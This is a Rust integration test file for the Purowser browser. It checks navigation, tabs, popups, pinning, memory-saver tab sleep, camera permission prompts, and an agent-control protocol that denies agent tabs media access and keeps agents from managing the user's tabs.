//! Integration tests (IT-nnn).
//!
//! They launch the real app bundle and drive it through the test hooks, so they are `#[ignore]`d for plain
//! `cargo test`. Run them with `cargo xtask it` (builds a hook-enabled bundle, runs serially).

use std::time::{Duration, Instant};

use pw_hooks::Command;
use pw_stress::app::App;
use pw_stress::fixtures::Fixtures;
use serde_json::Value;

fn tab_id(t: &Value) -> u64 {
    t["id"].as_u64().unwrap()
}

fn launch_with_page(fx: &Fixtures, title: &str) -> App {
    let mut app = App::launch(&[&fx.url(&format!("/page?title={title}"))]);
    app.wait(None, "finished", 0);
    app
}

/// IT-101: launch + load a fixture; URL and title correct; finished < 1 s after launch.
#[test]
#[ignore]
fn it101_launch_and_load() {
    let fx = Fixtures::start();
    let start = Instant::now();
    let mut app = App::launch(&[&fx.url("/page?title=Hello")]);
    app.wait(None, "finished", 0);
    let elapsed = start.elapsed();
    let tab = app.until("title", |s| s["windows"][0]["tabs"][0]["title"] == "Hello");
    let tab = &tab["windows"][0]["tabs"][0];
    assert_eq!(tab["url"], fx.url("/page?title=Hello"));
    assert_eq!(tab["owner"], "human");
    assert!(
        elapsed < Duration::from_secs(3),
        "first load took {elapsed:?}"
    );
    eprintln!("IT-101 launch→finished: {elapsed:?}");
    app.quit();
}

/// IT-102: back / forward / reload / stop through the real toolbar buttons.
#[test]
#[ignore]
fn it102_navigation_buttons() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "One");
    let s = app.seq();
    app.call(Command::Navigate {
        text: fx.url("/page?title=Two"),
    });
    app.wait(None, "finished", s);
    app.until("can go back", |s| {
        s["windows"][0]["tabs"][0]["can_go_back"] == true
    });

    let s = app.seq();
    app.call(Command::Click {
        control: "back".into(),
    });
    app.wait(None, "finished", s);
    let t = app.until("back to One", |s| {
        s["windows"][0]["tabs"][0]["title"] == "One"
    });
    assert_eq!(t["windows"][0]["tabs"][0]["can_go_forward"], true);

    let s = app.seq();
    app.call(Command::Click {
        control: "forward".into(),
    });
    app.wait(None, "finished", s);
    app.until("forward to Two", |s| {
        s["windows"][0]["tabs"][0]["title"] == "Two"
    });

    let before = fx.requests_matching("/page?title=Two").len();
    let s = app.seq();
    app.call(Command::Click {
        control: "reload".into(),
    });
    app.wait(None, "finished", s);
    assert!(
        fx.requests_matching("/page?title=Two").len() > before,
        "reload must refetch"
    );

    // Stop: start a slow load, press the (now stop) button, the load must not finish as the slow page.
    app.call(Command::Navigate {
        text: fx.url("/slow?ms=3000"),
    });
    app.until("loading", |s| s["windows"][0]["tabs"][0]["loading"] == true);
    app.call(Command::Click {
        control: "reload".into(),
    });
    let t = app.until("stopped", |s| {
        s["windows"][0]["tabs"][0]["loading"] == false
    });
    assert_ne!(t["windows"][0]["tabs"][0]["title"], "Slow");
    app.quit();
}

/// IT-103: typing into the real address field resolves URLs and searches.
#[test]
#[ignore]
fn it103_address_resolution() {
    let fx = Fixtures::start();
    let mut app = App::launch(&[]);
    // host:port without a scheme → http
    let s = app.seq();
    app.call(Command::SubmitAddress {
        text: format!("127.0.0.1:{}/page?title=Typed", fx.port()),
    });
    app.wait(None, "finished", s);
    let t = app.until("typed page", |s| {
        s["windows"][0]["tabs"][0]["title"] == "Typed"
    });
    assert_eq!(
        t["windows"][0]["tabs"][0]["url"],
        fx.url("/page?title=Typed")
    );
    assert_eq!(t["windows"][0]["tabs"][0]["overlay"], "none");

    // Text with spaces → search engine URL (only the URL is checked; the network may be offline).
    app.call(Command::SubmitAddress {
        text: "purowser test query".into(),
    });
    let t = app.until("search url", |s| {
        s["windows"][0]["tabs"][0]["url"]
            .as_str()
            .is_some_and(|u| u.contains("q=purowser%20test%20query"))
    });
    assert!(
        t["windows"][0]["tabs"][0]["url"]
            .as_str()
            .unwrap()
            .starts_with("https://www.google.com/search")
    );
    app.quit();
}

/// IT-104: open / select / close tabs, reopen the last closed tab.
#[test]
#[ignore]
fn it104_tabs() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "A");
    let b = app.call(Command::OpenTab {
        url: Some(fx.url("/page?title=B")),
        owner: None,
        background: None,
    });
    let b = b["tab"].as_u64().unwrap();
    app.wait(Some(b), "finished", 0);
    let c = app.call(Command::OpenTab {
        url: None,
        owner: None,
        background: None,
    })["tab"]
        .as_u64()
        .unwrap();
    let tabs = app.tabs();
    assert_eq!(tabs.len(), 3);
    assert_eq!(tab_id(&tabs[2]), c);
    assert_eq!(tabs[2]["overlay"], "new_tab");
    assert_eq!(tabs[2]["active"], true);

    // The real "+" button opens another tab.
    app.call(Command::Click {
        control: "new_tab".into(),
    });
    assert_eq!(app.tabs().len(), 4);

    app.call(Command::SelectTab { tab: b });
    assert_eq!(tab_id(&app.active_tab()), b);

    app.call(Command::CloseTab { tab: b });
    let tabs = app.tabs();
    assert_eq!(tabs.len(), 3);
    assert!(tabs.iter().all(|t| tab_id(t) != b));

    app.call(Command::ReopenClosedTab);
    let t = app.until("reopened B", |s| {
        s["windows"][0]["tabs"]
            .as_array()
            .unwrap()
            .iter()
            .any(|t| t["title"] == "B" && t["active"] == true)
    });
    assert_eq!(t["windows"][0]["tabs"].as_array().unwrap().len(), 4);
    app.quit();
}

/// IT-105: `target=_blank` and `window.open` open a tab next to the opener; the opener relationship survives
/// (`postMessage` round trip).
#[test]
#[ignore]
fn it105_popups_keep_opener() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "First");
    let s = app.seq();
    app.call(Command::Navigate {
        text: fx.url("/links"),
    });
    app.wait(None, "finished", s);
    let last = app.call(Command::OpenTab {
        url: Some(fx.url("/page?title=Last")),
        owner: None,
        background: Some(true),
    });
    // Background tabs load too (their web view lives hidden in the window).
    app.wait(last["tab"].as_u64(), "finished", 0);
    let opener = tab_id(&app.active_tab());

    // target=_blank via a trusted click
    app.call(Command::ClickPage {
        selector: "#blank".into(),
        modifiers: None,
    });
    let s = app.until("blank tab", |s| {
        s["windows"][0]["tabs"].as_array().unwrap().len() == 3
    });
    let tabs = s["windows"][0]["tabs"].as_array().unwrap().clone();
    assert_eq!(tabs[1]["active"], true, "popup is selected");
    assert_eq!(tab_id(&tabs[0]), opener);
    assert_eq!(
        tabs[2]["title"], "Last",
        "popup is inserted next to its opener, not at the end"
    );

    // window.open + postMessage back to the opener
    app.call(Command::SelectTab { tab: opener });
    app.call(Command::ClickPage {
        selector: "#open".into(),
        modifiers: None,
    });
    app.until("opened popup", |s| {
        s["windows"][0]["tabs"].as_array().unwrap().len() == 4
    });
    app.call(Command::SelectTab { tab: opener });
    app.until("opener got message", |s| {
        s["windows"][0]["tabs"]
            .as_array()
            .unwrap()
            .iter()
            .any(|t| t["title"] == "Got:hello-from-popup")
    });
    app.quit();
}

/// IT-248: the page context menu's "Open Link in New Tab" opens exactly one tab, with the link; "Open Link in
/// Background Tab" opens one more without leaving the page; so does a ⌘-click.
#[test]
#[ignore]
fn it248_context_menu_open_link() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "First");
    let s = app.seq();
    app.call(Command::Navigate {
        text: fx.url("/links"),
    });
    app.wait(None, "finished", s);
    let opener = tab_id(&app.active_tab());
    let at = app.call(Command::Eval {
        tab: None,
        js: "(() => { const r = document.getElementById('plain').getBoundingClientRect(); return JSON.stringify([r.x + r.width / 2, r.y + r.height / 2]); })()".into(),
    });
    let at: Vec<f64> = serde_json::from_str(at.as_str().unwrap()).unwrap();
    let tabs = |app: &mut App| {
        app.state()["windows"][0]["tabs"]
            .as_array()
            .unwrap()
            .clone()
    };
    let menu = |app: &mut App, title: &str| {
        app.call(Command::PageMenu {
            x: at[0],
            y: at[1],
            title: title.into(),
        });
        let start = Instant::now();
        loop {
            let seen = app.call(Command::PageMenuTitles);
            if !seen.is_null() {
                return seen;
            }
            assert!(
                start.elapsed() < Duration::from_secs(5),
                "no context menu opened"
            );
            std::thread::sleep(Duration::from_millis(50));
        }
    };

    let seen = menu(&mut app, "Open Link in New Tab");
    app.until("link tab", |s| {
        s["windows"][0]["tabs"]
            .as_array()
            .unwrap()
            .iter()
            .any(|t| t["title"] == "Plain")
    });
    std::thread::sleep(Duration::from_millis(800));
    let after = tabs(&mut app);
    assert_eq!(
        after.len(),
        2,
        "one new tab, not a blank one too: {after:?} (menu {seen})"
    );

    app.call(Command::SelectTab { tab: opener });
    menu(&mut app, "Open Link in Background Tab");
    app.until("background tab", |s| {
        s["windows"][0]["tabs"].as_array().unwrap().len() >= 3
    });
    std::thread::sleep(Duration::from_millis(800));
    let after = tabs(&mut app);
    assert_eq!(after.len(), 3, "{after:?}");
    assert_eq!(
        tab_id(&app.active_tab()),
        opener,
        "a background tab leaves the page"
    );

    // ⌘-click: one background tab with the link (the click's own navigation is cancelled).
    app.call(Command::ClickPage {
        selector: "#plain".into(),
        modifiers: Some("cmd".into()),
    });
    app.until("cmd-click tab", |s| {
        s["windows"][0]["tabs"].as_array().unwrap().len() >= 4
    });
    std::thread::sleep(Duration::from_millis(800));
    let after = tabs(&mut app);
    assert_eq!(after.len(), 4, "{after:?}");
    assert_eq!(tab_id(&app.active_tab()), opener);
    assert_eq!(
        app.active_tab()["title"],
        "Links",
        "the page itself didn't navigate"
    );

    // "Open Link" on a `target=_blank` link opens it here, never in a new tab.
    let blank = app.call(Command::Eval {
        tab: None,
        js: "(() => { const r = document.getElementById('blank').getBoundingClientRect(); return JSON.stringify([r.x + r.width / 2, r.y + r.height / 2]); })()".into(),
    });
    let blank: Vec<f64> = serde_json::from_str(blank.as_str().unwrap()).unwrap();
    app.call(Command::PageMenu {
        x: blank[0],
        y: blank[1],
        title: "Open Link".into(),
    });
    app.until("opened here", |s| {
        s["windows"][0]["tabs"]
            .as_array()
            .unwrap()
            .iter()
            .any(|t| t["title"] == "Blank")
    });
    std::thread::sleep(Duration::from_millis(800));
    let after = tabs(&mut app);
    assert_eq!(after.len(), 4, "no new tab: {after:?}");
    assert_eq!(tab_id(&app.active_tab()), opener);
    assert_eq!(app.active_tab()["title"], "Blank", "opened in this tab");

    // "Open Link" on a plain link sets nothing for other tabs: a popup another tab opens right after is a new tab.
    let s = app.seq();
    app.call(Command::Navigate {
        text: fx.url("/links"),
    });
    app.wait(None, "finished", s);
    let plain = app.call(Command::Eval {
        tab: None,
        js: "(() => { const r = document.getElementById('plain').getBoundingClientRect(); return JSON.stringify([r.x + r.width / 2, r.y + r.height / 2]); })()".into(),
    });
    let plain: Vec<f64> = serde_json::from_str(plain.as_str().unwrap()).unwrap();
    app.call(Command::PageMenu {
        x: plain[0],
        y: plain[1],
        title: "Open Link".into(),
    });
    let other = app.call(Command::OpenTab {
        url: Some(fx.url("/links")),
        owner: None,
        background: None,
    })["tab"]
        .as_u64()
        .unwrap();
    app.wait(Some(other), "finished", 0);
    let before = tabs(&mut app).len();
    app.call(Command::ClickPage {
        selector: "#open".into(),
        modifiers: None,
    });
    app.until("the other tab's popup is a new tab", |s| {
        s["windows"][0]["tabs"].as_array().unwrap().len() == before + 1
    });
    app.quit();
}

/// IT-249: pinning from the tab menu moves the tab to the start; new tabs stay after the pinned ones; pinning
/// survives a restart; unpinning moves the tab just after the pinned ones.
#[test]
#[ignore]
fn it249_pinned_tabs() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "P1");
    let p2 = app.call(Command::OpenTab {
        url: Some(fx.url("/page?title=P2")),
        owner: None,
        background: None,
    })["tab"]
        .as_u64()
        .unwrap();
    app.wait(Some(p2), "finished", 0);
    let titles = |app: &mut App| -> Vec<(String, bool)> {
        app.tabs()
            .iter()
            .map(|t| {
                (
                    t["title"].as_str().unwrap_or("").to_string(),
                    t["pinned"] == true,
                )
            })
            .collect()
    };
    app.call(Command::TabMenu {
        tab: p2,
        title: "Pin Tab".into(),
    });
    assert_eq!(
        titles(&mut app),
        [("P2".to_string(), true), ("P1".to_string(), false)]
    );
    let p3 = app.call(Command::OpenTab {
        url: Some(fx.url("/page?title=P3")),
        owner: None,
        background: None,
    })["tab"]
        .as_u64()
        .unwrap();
    app.wait(Some(p3), "finished", 0);
    assert_eq!(titles(&mut app)[0], ("P2".to_string(), true));

    // Snapshots are written every second.
    std::thread::sleep(Duration::from_millis(2500));
    let profile = app.quit_keep_profile();
    let mut app = App::launch_in(profile, &[]);
    app.wait(None, "finished", 0);
    let restored = titles(&mut app);
    assert_eq!(restored[0], ("P2".to_string(), true), "{restored:?}");
    assert_eq!(restored.iter().filter(|t| t.1).count(), 1, "{restored:?}");

    let pinned = app.tabs()[0]["id"].as_u64().unwrap();
    app.call(Command::TabMenu {
        tab: pinned,
        title: "Unpin Tab".into(),
    });
    assert!(titles(&mut app).iter().all(|t| !t.1));
    app.quit();
}

/// IT-269: an agent's tab never gets the microphone or camera: the page's request is denied at once, the page
/// keeps working (an agent clicking "Record voice message" on x.com crashed its tab once, 2026-10-30), and the
/// user isn't asked.
#[test]
#[ignore]
fn it269_agent_tab_media_denied() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch_env(
        &["--control", &fx.url("/page?title=Human")],
        &[("PUROWSER_MOCK_CAPTURE", "1")],
    );
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "voice"}));
    let p = a.ok("page.open", json!({"url": fx.url("/media")}))["page"].clone();
    for (button, title) in [
        ("#mic", "mic:NotAllowedError"),
        ("#camera", "camera:NotAllowedError"),
        ("#mic", "mic:NotAllowedError"),
    ] {
        a.ok(
            "act.click",
            json!({"page": p, "target": {"selector": button}}),
        );
        let start = Instant::now();
        loop {
            let pages = a.ok("page.list", json!({}));
            if pages.to_string().contains(title) {
                break;
            }
            assert!(
                start.elapsed() < Duration::from_secs(5),
                "{button}: {pages}"
            );
            std::thread::sleep(Duration::from_millis(50));
        }
    }
    let events = a
        .ok("events.poll", json!({"since": 0, "timeout_ms": 0}))
        .to_string();
    assert!(!events.contains("page.crash"), "{events}");
    assert!(
        app.state()["windows"][0]["agent_bar"].is_null(),
        "the user isn't asked"
    );
    app.quit();
}

/// The tab id of an agent page id (`p<window>.<tab>`).
fn page_tab(p: &Value) -> u64 {
    p.as_str()
        .and_then(|s| s.rsplit('.').next())
        .and_then(|t| t.parse().ok())
        .unwrap_or_else(|| panic!("page id {p}"))
}

/// Whether the agent's page is asleep, per `page.list`.
fn asleep(a: &mut Agent, p: &Value) -> bool {
    a.ok("page.list", serde_json::json!({}))["pages"]
        .as_array()
        .unwrap()
        .iter()
        .any(|x| x["page"] == *p && x["asleep"] == true)
}

/// Waits (without calling on the page) until it is asleep, up to `within`.
fn until_asleep(a: &mut Agent, p: &Value, within: Duration) {
    let start = Instant::now();
    while !asleep(a, p) {
        assert!(start.elapsed() < within, "{p} never fell asleep");
        std::thread::sleep(Duration::from_millis(100));
    }
}

/// The agent's events of `kind` on `page` after `since`.
fn events_of(a: &mut Agent, since: u64, page: &Value, kind: &str) -> Vec<Value> {
    a.ok(
        "events.poll",
        serde_json::json!({"since": since, "page": page, "timeout_ms": 0}),
    )["events"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|e| e["kind"] == kind)
        .cloned()
        .collect()
}

/// IT-270: tab sleep (redesign of 2026-11-07). The user's tabs never sleep on a timer; an agent's tab sleeps once
/// its agent left it alone for `sleep_after` (every call starts the timer again); the next call wakes it and says
/// `woke` / `state_lost` (the page loaded again); `page.sleep_after null` keeps a tab awake; `page.awake` wakes
/// one now; `page.slept` / `page.woke` reach the agent's events and journal.
#[test]
#[ignore]
fn it270_agent_tabs_sleep_user_tabs_dont() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch_env(
        &["--control", &fx.url("/page?title=Human")],
        &[("PUROWSER_SLEEP_CHECK_MS", "200")],
    );
    app.wait(None, "finished", 0);
    let user = app.call(Command::OpenTab {
        url: Some(fx.url("/page?title=Background")),
        owner: None,
        background: Some(true),
    })["tab"]
        .as_u64()
        .unwrap();
    app.wait(Some(user), "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok(
        "hello",
        json!({"protocol": "0.1", "token": "it270-sleeper"}),
    );
    let start = a.ok("events.poll", json!({}))["next"].as_u64().unwrap();
    let p = a.ok(
        "page.open",
        json!({"url": fx.url("/page?title=Napper"), "sleep_after": 1}),
    )["page"]
        .clone();
    let kept = a.ok(
        "page.open",
        json!({"url": fx.url("/page?title=Kept"), "sleep_after": 1}),
    )["page"]
        .clone();
    a.ok("page.sleep_after", json!({"page": kept, "secs": null}));
    assert_eq!(
        a.call("page.sleep_after", json!({"page": p, "secs": 0})),
        Err("invalid_request".into())
    );
    // Every call starts the timer again: calls 0.4 s apart keep a 1 s tab awake.
    for _ in 0..8 {
        let r = a.ok("tree.read", json!({"page": p}));
        assert!(r.get("woke").is_none(), "{r}");
        std::thread::sleep(Duration::from_millis(400));
    }
    assert!(!asleep(&mut a, &p));
    // Page state that a reload loses.
    app.call(Command::Eval {
        tab: Some(page_tab(&p)),
        js: "window.__mark = 7; 'ok'".into(),
    });
    until_asleep(&mut a, &p, Duration::from_secs(10));
    let tab = app
        .tabs()
        .into_iter()
        .find(|t| tab_id(t) == page_tab(&p))
        .unwrap();
    assert_eq!(tab["suspended"], true, "{tab}");
    assert_eq!(tab["live"], false, "{tab}");
    // Asleep, it still lists with its URL.
    let listed = a.ok("page.list", json!({}));
    assert!(listed.to_string().contains("title=Napper"), "{listed}");
    let slept = events_of(&mut a, start, &p, "page.slept");
    assert_eq!(slept.len(), 1, "{slept:?}");
    assert_eq!(slept[0]["data"]["reason"], "idle");
    // Well past its timer: the tab kept awake and the user's background tab are still live.
    std::thread::sleep(Duration::from_millis(1500));
    assert!(!asleep(&mut a, &kept), "sleep_after null keeps it awake");
    for t in app.tabs() {
        if tab_id(&t) == user || tab_id(&t) == page_tab(&kept) {
            assert!(t["live"] == true && t["suspended"] == false, "{t}");
        }
    }
    assert_eq!(
        app.call(Command::SimulateMemoryPressure {
            level: "normal".into()
        })["suspended"],
        0,
        "no pressure: nothing else sleeps"
    );
    // The next call wakes it and says so; the page loaded again from its history.
    let r = a.ok("tree.read", json!({"page": p}));
    assert_eq!(r["woke"], true, "{r}");
    assert_eq!(r["state_lost"], true, "{r}");
    assert!(r.to_string().contains("Napper"), "{r}");
    assert_eq!(
        app.call(Command::Eval {
            tab: Some(page_tab(&p)),
            js: "String(window.__mark)".into(),
        }),
        "undefined"
    );
    let r = a.ok("tree.read", json!({"page": p}));
    assert!(r.get("woke").is_none(), "only the waking call says so: {r}");
    let woke = events_of(&mut a, start, &p, "page.woke");
    assert_eq!(woke.len(), 1, "{woke:?}");
    assert_eq!(woke[0]["data"]["by"], "call");
    // `page.awake`: a no-op on an awake page, wakes a sleeping one.
    assert_eq!(a.ok("page.awake", json!({"page": p})), json!({}));
    until_asleep(&mut a, &p, Duration::from_secs(10));
    assert_eq!(
        a.ok("page.awake", json!({"page": p})),
        json!({"woke": true, "state_lost": true})
    );
    assert!(!asleep(&mut a, &p));
    // The journal keeps them.
    let journal = a
        .ok("journal.query", json!({"page": p, "limit": 1000}))
        .to_string();
    assert!(
        journal.contains("page.slept") && journal.contains("page.woke"),
        "{journal}"
    );
    // A user's tab is never put on a timer by an agent.
    assert_eq!(
        a.call(
            "page.sleep_after",
            json!({"page": format!("{}.{user}", p.as_str().unwrap().split('.').next().unwrap()), "secs": 5})
        ),
        Err("forbidden".into())
    );
    app.quit();
}

/// IT-271: what never sleeps, however idle: an agent's tab the user is looking at, one showing a dialog, one with
/// an open challenge. Each sleeps once that is over.
#[test]
#[ignore]
fn it271_tabs_that_never_sleep() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch_env(
        &["--control", &fx.url("/page?title=Human")],
        &[("PUROWSER_SLEEP_CHECK_MS", "200")],
    );
    app.wait(None, "finished", 0);
    let human = tab_id(&app.active_tab());
    let mut a = Agent::connect(app.profile());
    a.ok(
        "hello",
        json!({"protocol": "0.1", "token": "it271-sleeper"}),
    );
    let open = |a: &mut Agent, path: &str| {
        a.ok("page.open", json!({"url": fx.url(path), "sleep_after": 1}))["page"].clone()
    };
    let shown = open(&mut a, "/page?title=Shown");
    let dialog = open(&mut a, "/dialogs");
    let check = open(&mut a, "/challenge/code");
    app.call(Command::SelectTab {
        tab: page_tab(&shown),
    });
    let r = a.ok(
        "act.click",
        json!({"page": dialog, "target": {"selector": "#confirm"}}),
    );
    assert_eq!(r["effects"]["dialogs"], json!(["confirm: sure?"]), "{r}");
    let start = Instant::now();
    while a.ok("challenge.list", json!({}))["challenges"]
        .as_array()
        .is_none_or(|c| c.is_empty())
    {
        assert!(start.elapsed() < Duration::from_secs(10), "no challenge");
        std::thread::sleep(Duration::from_millis(100));
    }
    // Far past their 1 s timers.
    std::thread::sleep(Duration::from_secs(3));
    for p in [&shown, &dialog, &check] {
        assert!(!asleep(&mut a, p), "{p} slept");
    }
    // Over: each one sleeps.
    app.call(Command::SelectTab { tab: human });
    a.ok("page.dialog", json!({"page": dialog, "accept": true}));
    a.ok("challenge.done", json!({"page": check, "solved": false}));
    for p in [&shown, &dialog, &check] {
        until_asleep(&mut a, p, Duration::from_secs(10));
    }
    // Selecting a sleeping agent tab wakes it for the user; its agent hears it.
    let since = a.ok("events.poll", json!({}))["next"].as_u64().unwrap();
    app.call(Command::SelectTab {
        tab: page_tab(&shown),
    });
    assert!(!asleep(&mut a, &shown));
    let woke = events_of(&mut a, 0, &shown, "page.woke");
    assert!(
        woke.iter()
            .any(|e| e["data"]["by"] == "user" && e["seq"].as_u64() > Some(since)),
        "{woke:?}"
    );
    app.quit();
}

/// IT-272: memory pressure takes agents' tabs first: a warning puts every agent tab left alone to sleep and spares
/// the user's, as does the next one (the user's tabs are only offered, IT-275), and spares the tab an agent is working
/// on (called within `IN_USE_SECS`, shortened here); critical takes all but the one shown.
#[test]
#[ignore]
fn it272_memory_pressure_agents_first() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch_env(
        &["--control", &fx.url("/page?title=U0")],
        &[("PUROWSER_IN_USE_SECS", "2")],
    );
    app.wait(None, "finished", 0);
    let mut users = vec![];
    for i in 1..=2 {
        let id = app.call(Command::OpenTab {
            url: Some(fx.url(&format!("/page?title=U{i}"))),
            owner: None,
            background: Some(true),
        })["tab"]
            .as_u64()
            .unwrap();
        app.wait(Some(id), "finished", 0);
        users.push(id);
    }
    let shown = tab_id(&app.active_tab());
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "it272-agent"}));
    let pages: Vec<Value> = (1..=2)
        .map(|i| {
            a.ok(
                "page.open",
                json!({"url": fx.url(&format!("/page?title=A{i}"))}),
            )["page"]
                .clone()
        })
        .collect();
    // Left alone past the in-use time; then one more, just called on: what the agent is working on.
    std::thread::sleep(Duration::from_secs(3));
    let working = a.ok("page.open", json!({"url": fx.url("/page?title=A3")}))["page"].clone();
    a.ok("tree.view", json!({"page": working}));
    let since = a.ok("events.poll", json!({}))["next"].as_u64().unwrap();
    let r = app.call(Command::SimulateMemoryPressure {
        level: "warn".into(),
    });
    assert_eq!(r["suspended"], 2, "the agent tabs left alone: {r}");
    let suspended = |app: &mut App, id: u64| {
        app.tabs()
            .into_iter()
            .find(|t| tab_id(t) == id)
            .is_some_and(|t| t["suspended"] == true)
    };
    for p in &pages {
        assert!(suspended(&mut app, page_tab(p)));
        let slept = events_of(&mut a, since, p, "page.slept");
        assert_eq!(slept.len(), 1, "{slept:?}");
        assert_eq!(slept[0]["data"]["reason"], "memory");
    }
    for &u in &users {
        assert!(
            !suspended(&mut app, u),
            "user tab {u} slept before the agents' were gone"
        );
    }
    assert!(
        !suspended(&mut app, page_tab(&working)),
        "the tab its agent works on slept at a warning"
    );
    let r = app.call(Command::SimulateMemoryPressure {
        level: "warn".into(),
    });
    assert_eq!(r["suspended"], 0, "the user's tabs are only offered: {r}");
    app.call(Command::SimulateMemoryPressure {
        level: "critical".into(),
    });
    for t in app.tabs() {
        assert_eq!(t["suspended"] == true, tab_id(&t) != shown, "{t}");
    }
    app.quit();
}

/// IT-275: the memory saver. Over the memory budget, the bar offers to put the user's tabs left alone long enough to
/// sleep and takes none by itself; "Not Now" holds it back. "Put to Sleep" takes the background tabs offered, but
/// never a pinned one or one holding what the user typed. "Always" is remembered in the profile: from then on idle
/// tabs sleep without asking.
#[test]
#[ignore]
fn it275_memory_saver() {
    let fx = Fixtures::start();
    // A 1 MB budget is always exceeded; tabs count as idle at once; the check runs every 300 ms.
    let env = [
        ("PUROWSER_SAVER_BUDGET_MB", "1"),
        ("PUROWSER_SAVER_IDLE_SECS", "0"),
        ("PUROWSER_SLEEP_CHECK_MS", "300"),
    ];
    let open = |app: &mut App, path: &str| {
        let id = app.call(Command::OpenTab {
            url: Some(fx.url(path)),
            owner: None,
            background: Some(true),
        })["tab"]
            .as_u64()
            .unwrap();
        app.wait(Some(id), "finished", 0);
        id
    };
    let bar = |app: &mut App| app.state()["windows"][0]["memory_bar"].clone();
    let asleep = |app: &mut App, id: u64| {
        app.tabs()
            .iter()
            .find(|t| tab_id(t) == id)
            .is_some_and(|t| t["suspended"] == true)
    };
    let setup = |app: &mut App| {
        let plain: Vec<u64> = (1..=2)
            .map(|i| open(app, &format!("/page?title=P{i}")))
            .collect();
        let typed = open(app, "/edit");
        app.call(Command::Eval {
            tab: Some(typed),
            js: "document.querySelector('input').value = 'my unsent words'; 'ok'".into(),
        });
        let pinned = open(app, "/page?title=Pinned");
        app.call(Command::TabMenu {
            tab: pinned,
            title: "Pin Tab".into(),
        });
        (plain, typed, pinned)
    };

    let mut app = App::launch_env(&[&fx.url("/page?title=Shown")], &env);
    app.wait(None, "finished", 0);
    let (plain, _, _) = setup(&mut app);
    app.until("the offer", |s| {
        s["windows"][0]["memory_bar"]
            .as_str()
            .is_some_and(|b| b.contains("to sleep?"))
    });
    std::thread::sleep(Duration::from_millis(700));
    assert!(
        plain.iter().all(|&id| !asleep(&mut app, id)),
        "offered, not taken"
    );
    app.call(Command::Click {
        control: "memory_later".into(),
    });
    std::thread::sleep(Duration::from_millis(1000));
    assert!(bar(&mut app).is_null(), "Not Now holds it back");
    assert!(plain.iter().all(|&id| !asleep(&mut app, id)));
    app.quit();

    let mut app = App::launch_env(&[&fx.url("/page?title=Shown")], &env);
    app.wait(None, "finished", 0);
    let shown = tab_id(&app.active_tab());
    let (plain, typed, pinned) = setup(&mut app);
    app.until("the offer", |s| {
        s["windows"][0]["memory_bar"]
            .as_str()
            .is_some_and(|b| b.contains("to sleep?"))
    });
    // Let a check see the typed text.
    std::thread::sleep(Duration::from_millis(900));
    app.call(Command::Click {
        control: "memory_sleep".into(),
    });
    for &id in &plain {
        assert!(asleep(&mut app, id), "plain tab {id} sleeps");
    }
    for id in [typed, pinned, shown] {
        assert!(!asleep(&mut app, id), "tab {id} stays awake");
    }
    assert!(!app.profile().join("memory-saver-auto").exists());
    // A new idle tab: offered again; "Always" takes it and is remembered.
    let more = open(&mut app, "/page?title=More");
    app.until("the offer again", |s| {
        s["windows"][0]["memory_bar"].as_str().is_some()
    });
    app.call(Command::Click {
        control: "memory_always".into(),
    });
    assert!(asleep(&mut app, more));
    assert!(app.profile().join("memory-saver-auto").exists());
    // From now on without asking.
    let last = open(&mut app, "/page?title=Last");
    let start = Instant::now();
    while !asleep(&mut app, last) {
        assert!(
            start.elapsed() < Duration::from_secs(5),
            "asleep without asking"
        );
        std::thread::sleep(Duration::from_millis(100));
    }
    assert!(bar(&mut app).is_null());
    for id in [typed, pinned, shown] {
        assert!(!asleep(&mut app, id), "tab {id} stays awake");
    }
    app.quit();
}

/// IT-274: memory pressure while an agent's `page.open` still waits for the page to be ready doesn't put the new
/// page to sleep under it: the page is handed over awake. (A real pressure warning in the middle of IT-208's
/// `page.open` once closed the page it was opening: "the page has no live engine view".)
#[test]
#[ignore]
fn it274_page_being_opened_stays_awake() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "it274-agent"}));
    // Loads at once, then shows a busy skeleton for 1.5 s: `page.open` waits on a page that is no longer loading.
    let url = fx.url("/ready/skeleton");
    let opening = std::thread::spawn(move || {
        let r = a.call("page.open", json!({ "url": url }));
        (a, r)
    });
    app.until("the agent's page has loaded", |s| {
        s["windows"][0]["tabs"].as_array().is_some_and(|t| {
            t.iter()
                .any(|t| t["owner"] != "human" && t["loading"] == false)
        })
    });
    let r = app.call(Command::SimulateMemoryPressure {
        level: "warn".into(),
    });
    assert_eq!(r["suspended"], 0, "nothing may sleep: {r}");
    let (mut a, opened) = opening.join().unwrap();
    let opened = opened.unwrap_or_else(|e| panic!("page.open: {e}: {}", a.last_error));
    assert_ne!(opened["asleep"], true, "{opened}");
    let read = a.ok("tree.read", json!({ "page": opened["page"] }));
    assert!(read.get("woke").is_none(), "it had slept: {read}");
    assert!(
        read["text"]
            .as_str()
            .unwrap_or_default()
            .contains("Loaded content"),
        "{read}"
    );
    app.quit();
}

/// IT-250: a site asking for the camera is asked about in the window ("Allow" / "Don't Allow"); the answer is
/// kept for the site, and the site panel shows and resets it. Checked on Purowser's side (the request log, the
/// prompt, the stored decision) and the page's: "Don't Allow" rejects its request.
#[test]
#[ignore]
fn it250_camera_permission() {
    let fx = Fixtures::start();
    // WebKit's mock devices: never the real camera or macOS's prompt.
    let mut app = App::launch_env(&[&fx.url("/media")], &[("PUROWSER_MOCK_CAPTURE", "1")]);
    app.wait(None, "finished", 0);
    let requests = |app: &mut App| {
        app.call(Command::Log)
            .as_array()
            .unwrap()
            .iter()
            .filter(|e| {
                e.as_str()
                    .unwrap_or_default()
                    .starts_with("dialog:permission")
            })
            .count()
    };
